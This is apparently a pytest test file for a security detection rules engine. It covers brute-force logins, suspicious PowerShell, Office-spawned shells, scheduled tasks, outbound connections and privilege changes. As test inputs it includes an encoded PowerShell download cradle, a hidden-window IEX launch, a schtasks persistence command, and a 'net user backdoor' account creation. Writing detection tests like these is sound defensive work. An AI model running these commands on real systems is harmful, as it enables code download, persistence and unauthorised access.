import base64
from datetime import UTC, datetime, timedelta

import pytest

from app.detect.rules import (
    MultipleFailedLogins,
    PrivilegeChange,
    ScheduledTaskCreation,
    SuccessAfterFailures,
    SuspiciousPowerShell,
    UnusualOutboundConnection,
    UnusualProcessExecution,
    is_external_ip,
)
from app.schema import Event, NetworkInfo, ProcessInfo, Severity, Source

T0 = datetime(2026, 3, 1, 12, 0, 0, tzinfo=UTC)
_n = 0


def ev(event_type, sec=0, *, user="alice", host="h1", ip=None, proc=None, net=None, **extra):
    global _n
    _n += 1
    network = net or (NetworkInfo(src_ip=ip) if ip else None)
    return Event(
        event_id=f"e{_n}", timestamp=T0 + timedelta(seconds=sec), timestamp_original="x",
        source=Source.SYNTHETIC, event_type=event_type, hostname=host, username=user,
        process=proc, network=network, raw_ref=f"r:{_n}", raw_hash="h", extra=extra)


def proc(name, cmd=None, parent=None):
    return ProcessInfo(name=name, command_line=cmd, parent_name=parent)


def fails(n, spacing=1, ip="203.0.113.9", start=0):
    return [ev("auth.failure", start + i * spacing, ip=ip) for i in range(n)]


# ---- multiple_failed_logins -------------------------------------------------
def test_failed_logins_threshold_boundary():
    rule = MultipleFailedLogins()
    assert rule.evaluate(fails(9)) == []
    (d,) = rule.evaluate(fails(10))
    assert len(d.event_ids) == 10 and "203.0.113.9" in d.explanation


def test_failed_logins_must_fit_in_window():
    assert MultipleFailedLogins().evaluate(fails(10, spacing=60)) == []  # 9 min span > 300 s


def test_failed_logins_separate_sources_not_combined():
    events = fails(6, ip="203.0.113.1") + fails(6, ip="203.0.113.2")
    assert MultipleFailedLogins().evaluate(events) == []


def test_failed_logins_two_bursts_and_severity():
    events = fails(10) + fails(25, start=3600)
    first, second = MultipleFailedLogins().evaluate(events)
    assert first.severity == Severity.MEDIUM and second.severity == Severity.HIGH
    assert not set(first.event_ids) & set(second.event_ids)


def test_failed_logins_without_ip_group_by_host_user():
    events = [ev("auth.failure", i, user="root") for i in range(10)]
    (d,) = MultipleFailedLogins().evaluate(events)
    assert d.entities["usernames"] == ["root"]


# ---- success_after_failures -------------------------------------------------
def test_success_after_failures_fires_and_cites_all_events():
    events = [*fails(5), ev("auth.success", 60, user="deploy", ip="203.0.113.9")]
    (d,) = SuccessAfterFailures().evaluate(events)
    assert len(d.event_ids) == 6 and d.severity == Severity.HIGH
    assert {m["id"]: m["basis"] for m in d.mitre} == {"T1110": "observed", "T1078": "inferred"}


def test_success_after_few_failures_or_other_ip_or_too_late_is_ignored():
    rule = SuccessAfterFailures()
    assert rule.evaluate([*fails(4), ev("auth.success", 30, ip="203.0.113.9")]) == []
    assert rule.evaluate([*fails(6), ev("auth.success", 30, ip="198.51.100.1")]) == []
    assert rule.evaluate([*fails(6), ev("auth.success", 5000, ip="203.0.113.9")]) == []
    assert rule.evaluate([ev("auth.success", 30, ip="203.0.113.9"), *fails(6, start=60)]) == []


# ---- suspicious_powershell --------------------------------------------------
def _ps(cmd, parent=None):
    return ev("process.create", proc=proc("powershell.exe", cmd, parent))


def test_powershell_encoded_command_decodes_payload_without_running_it():
    payload = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://x')"
                               .encode("utf-16-le")).decode()
    (d,) = SuspiciousPowerShell().evaluate([_ps(f"powershell.exe -nop -w hidden -enc {payload}")])
    assert d.severity == Severity.HIGH
    assert "encoded_command" in d.details["indicators"]
    assert "download_cradle" in d.details["indicators"]  # found inside the decoded payload
    assert "DownloadString" in d.details["decoded_command"]


def test_powershell_office_parent_is_critical():
    (d,) = SuspiciousPowerShell().evaluate(
        [_ps("powershell -c IEX(x)", parent="WINWORD.EXE")])
    assert d.severity == Severity.CRITICAL


def test_powershell_benign_and_weak_only():
    rule = SuspiciousPowerShell()
    assert rule.evaluate([_ps("powershell.exe -File C:\\scripts\\backup.ps1")]) == []
    assert rule.evaluate([_ps("powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1")]) == []
    (d,) = rule.evaluate([_ps("powershell -nop -w hidden -ep bypass -File a.ps1")])
    assert d.severity == Severity.MEDIUM


def test_powershell_rule_ignores_other_processes_and_bad_base64():
    rule = SuspiciousPowerShell()
    assert rule.evaluate([ev("process.create", proc=proc("notepad.exe", "-enc AAAAAAAAAAAAAAAA"))]) == []
    (d,) = rule.evaluate([_ps("powershell -enc !!!notbase64!!!AAAAAAAA")])
    assert d.details["decoded_command"] is None or d.details["decoded_command"] == ""


# ---- unusual_process_execution ---------------------------------------------
def test_office_spawning_shell_vs_normal_parent():
    rule = UnusualProcessExecution()
    bad = ev("process.create", proc=proc("cmd.exe", "cmd /c whoami", "EXCEL.EXE"))
    ok = ev("process.create", proc=proc("cmd.exe", "cmd /c dir", "explorer.exe"))
    ok2 = ev("process.create", proc=proc("chrome.exe", "chrome", "WINWORD.EXE"))
    assert [d.event_ids for d in rule.evaluate([bad, ok, ok2])] == [(bad.event_id,)]


# ---- scheduled_task_creation ------------------------------------------------
def test_scheduled_task_severity_elevation():
    rule = ScheduledTaskCreation()
    plain = ev("process.create", proc=proc(
        "schtasks.exe", r'schtasks /create /tn Backup /tr "C:\Program Files\bk.exe" /sc daily',
        "explorer.exe"))
    bad = ev("process.create", proc=proc(
        "schtasks.exe", r"schtasks /create /tn Updater /tr C:\Users\Public\u.exe", "powershell.exe"))
    query = ev("process.create", proc=proc("schtasks.exe", "schtasks /query", "cmd.exe"))
    d_plain, d_bad = rule.evaluate([plain, bad, query])
    assert d_plain.severity == Severity.MEDIUM and d_bad.severity == Severity.HIGH
    assert d_bad.details["task_name"] == "Updater"
    assert d_bad.details["task_action"] == r"C:\Users\Public\u.exe"


# ---- unusual_outbound_connection -------------------------------------------
def _conn(name, dst):
    return ev("network.connect", proc=proc(name), net=NetworkInfo(dst_ip=dst, dst_port=443))


def test_outbound_external_vs_internal_vs_browser():
    rule = UnusualOutboundConnection()
    hit = _conn("powershell.exe", "198.51.100.23")
    events = [hit, _conn("powershell.exe", "10.1.2.3"), _conn("chrome.exe", "198.51.100.23"),
              _conn("powershell.exe", "not-an-ip")]
    assert [d.event_ids for d in rule.evaluate(events)] == [(hit.event_id,)]


@pytest.mark.parametrize("ip,expected", [
    ("8.8.8.8", True), ("198.51.100.23", True), ("10.0.0.1", False), ("172.16.5.5", False),
    ("172.32.0.1", True), ("192.168.1.1", False), ("127.0.0.1", False), ("::1", False),
    ("fe80::1", False), ("2606:4700::1", True), ("224.0.0.1", False), ("", False), (None, False),
    ("garbage", False),
])
def test_is_external_ip(ip, expected):
    assert is_external_ip(ip) is expected


# ---- privilege_change -------------------------------------------------------
def test_privilege_change_sudo_shell_vs_ordinary_sudo():
    rule = PrivilegeChange()
    shell = ev("privilege.sudo", proc=proc("sudo", "/bin/bash"), target_user="root")
    ordinary = ev("privilege.sudo", proc=proc("sudo", "/usr/bin/apt update"), target_user="root")
    other_user = ev("privilege.sudo", proc=proc("sudo", "/bin/bash"), target_user="postgres")
    (d,) = rule.evaluate([shell, ordinary, other_user])
    assert d.event_ids == (shell.event_id,)


def test_privilege_change_windows_account_commands():
    rule = PrivilegeChange()
    admin = ev("process.create", proc=proc("net.exe", "net localgroup administrators bob /add"))
    user = ev("process.create", proc=proc("net.exe", "net user backdoor P@ss /add"))
    benign = ev("process.create", proc=proc("net.exe", "net user bob"))
    d1, d2 = rule.evaluate([admin, user, benign])
    assert d1.mitre[0]["id"] == "T1098" and d2.mitre[0]["id"] == "T1136.001"


# ---- shared properties ------------------------------------------------------
def test_unknown_rule_parameter_rejected():
    with pytest.raises(ValueError):
        MultipleFailedLogins(thresold=3)


def test_detection_ids_are_deterministic_and_input_order_independent():
    events = fails(12)
    a = MultipleFailedLogins().evaluate(events)
    b = MultipleFailedLogins().evaluate(list(reversed(events)))
    assert [d.detection_id for d in a] == [d.detection_id for d in b]
    assert a[0].detection_id.startswith("det_")


def test_every_rule_publishes_complete_metadata():
    from app.detect.engine import rule_catalog
    ids = set()
    for m in rule_catalog():
        assert m["rule_id"] and m["description"] and m["mitre"] and m["event_types"]
        assert all(t["url"].startswith("https://attack.mitre.org/techniques/") for t in m["mitre"])
        ids.add(m["rule_id"])
    assert len(ids) == 7
